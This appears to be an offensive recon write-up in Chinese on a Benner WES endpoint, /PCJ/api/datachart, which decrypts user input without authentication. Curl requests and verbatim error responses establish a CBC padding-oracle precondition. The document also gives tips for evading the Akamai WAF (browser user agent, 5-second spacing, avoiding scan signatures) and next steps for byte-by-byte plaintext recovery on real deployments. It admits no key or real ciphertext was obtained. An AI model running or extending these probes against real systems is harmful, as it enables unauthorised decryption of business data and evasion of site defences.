# Benner WES /PCJ/api/datachart 匿名对称块解密接口（CBC padding oracle 前置）

## 结论
`POST /PCJ/api/datachart/` 零凭据可达 ASP.NET 控制器（无 Cookie / Authorization），把 user-supplied `cipherText`
直接交给服务端对称解密：**Base64 解码 → 16 字节块（AES/Rijndael）→ PKCS7 去填充**，且异常原样回显（不是统一错误页）。

四种输入拿到三种逐字可分的错误档：

| body（Content-Type: application/json; charset=utf-8） | 解码后长度 | 回显 |
|---|---|---|
| `{"cipherText":"AAAA"}`（对象） | —（不绑定） | 500 `Value cannot be null.\r\nParameter name: cipherText` |
| `"AAAA"`（JSON 字符串字面量） | base64 → 3B | 500 `The input data is not a complete block.` |
| `"AAAAAAAAAAAAAAAAAAAAAA=="` | base64 → 16B | 500 `Padding is invalid and cannot be removed.` |
| `"00000000000000000000000000000000"`（32 个 `0`） | base64 → 24B | 500 `The input data is not a complete block.` |

推论（逐条都有对应分支）：
1. 控制器匿名可达，参数名为 `cipherText`；
2. 输入按 **Base64** 解码（第 4 行是关键：若按 hex 解释会是 16B 并落到 padding 档）；
3. 输入长度须为 **16 的倍数**，随后进入 **PKCS7 填充校验** → 真在做 16B 块解密；
4. 两种填充/长度错误可区分 → **CBC padding oracle 的驱动面前置条件成立**。

## 边界（不要过度声称）
- 本轮**未取得密钥，也未取得任何服务端密文** → 没有读到业务数据/PII。
- 前端 bundle 里**没有任何加密实现**，`cipherText` 由服务端图表 widget 下发。不要在前端找 key。
- 只有拿到一份真实服务端密文后，才能把它升级为逐字节解密；若服务端解密前校验 MAC/签名，则 oracle 不成立。

## 前置条件
- Benner WES 系应用，路径前缀 `/PCJ/`（随模块变），公网可达。
- 零账号、零 Cookie、零 Authorization、零 API key。
- 普通浏览器 UA 可过前置 Akamai；请求间隔 ≥5s，带扫描/SQLi 特征会被 403。
- 本机挂代理时必须 `curl -sk --noproxy '*'`（requests 用 `trust_env=False`），否则代理页会造出假 500/假 200。

## 1) 基线：对象形式不绑定 → 证明匿名可达 + 参数名
```bash
curl -sk --noproxy '*' -i -X POST 'https://<HOST>/PCJ/api/datachart/' \
  -H 'Content-Type: application/json; charset=utf-8' \
  -d '{"cipherText":"AAAA"}'
```
回显：`HTTP 500`，`Value cannot be null.\r\nParameter name: cipherText`

## 2) 非块倍数（base64 3B）
```bash
curl -sk --noproxy '*' -i -X POST 'https://<HOST>/PCJ/api/datachart/' \
  -H 'Content-Type: application/json; charset=utf-8' -d '"AAAA"'
```
回显：`HTTP 500`，`The input data is not a complete block.`

## 3) 16 字节块对齐 → 进入 PKCS7 校验
```bash
curl -sk --noproxy '*' -i -X POST 'https://<HOST>/PCJ/api/datachart/' \
  -H 'Content-Type: application/json; charset=utf-8' -d '"AAAAAAAAAAAAAAAAAAAAAA=="'
```
回显：`HTTP 500`，`Padding is invalid and cannot be removed.`

## 4) 排除 hex/明文解释
```bash
curl -sk --noproxy '*' -i -X POST 'https://<HOST>/PCJ/api/datachart/' \
  -H 'Content-Type: application/json; charset=utf-8' \
  -d '"00000000000000000000000000000000"'
```
回显：`HTTP 500`，`The input data is not a complete block.`（32 字符 base64→24B；若是 hex 会得 16B/padding 档）

## 5) 对照与反向判据
```bash
curl -sk --noproxy '*' -i 'https://<HOST>/PCJ/api/datachart/'          # 405，排除 SPA 回落
curl -sk --noproxy '*' -i 'https://<HOST>/PCJ/api/datachart/1'         # 500 {"Message":"An error has occurred."}
curl -sk --noproxy '*' 'https://<HOST>/PCJ/api/tile'                   # 200 但只回显视图模型（真实/随机视图同为 Value=null）
```

## 6) 下一步（驱动面 → 真解密）
1. 找一份**服务端下发**的 `cipherText`：图表 widget 响应、页面内联数据、其他 `/PCJ/api` 响应的加密字段。
2. 用标准 CBC padding oracle 脚本逐字节恢复明文（16B 块；注意服务端错误文案即 oracle 信号）。
3. 判 MAC：翻转密文 1 bit，若从 `Padding is invalid` 变成 `not a complete block`/整体校验失败，说明有前置完整性校验 → oracle 不成立。

## 失败时的常见原因
| 现象 | 原因 / 处置 |
|---|---|
| `Value cannot be null. Parameter name: cipherText` | 发了对象 `{"cipherText":...}` 或 query/form；必须发 JSON **字符串字面量** |
| 200 返回 index.html / 405 | 路径前缀或方法不对（WES 模块前缀随部署变，本例 `/PCJ`）；必须带尾部斜杠 |
| 403 + Akamai 页 | 请求带 SQLi/扫描特征或频率过高；正常 UA、≥5s 间隔 |
| 代理环境下文案/状态码不可复现 | 加 `--noproxy '*'`；代理页会伪造 200/500 |
| 直接 401 | 该部署把此控制器罩在授权后；同产品可改打 `/PCJ/api/views` 匿名元数据面（kb id=1664） |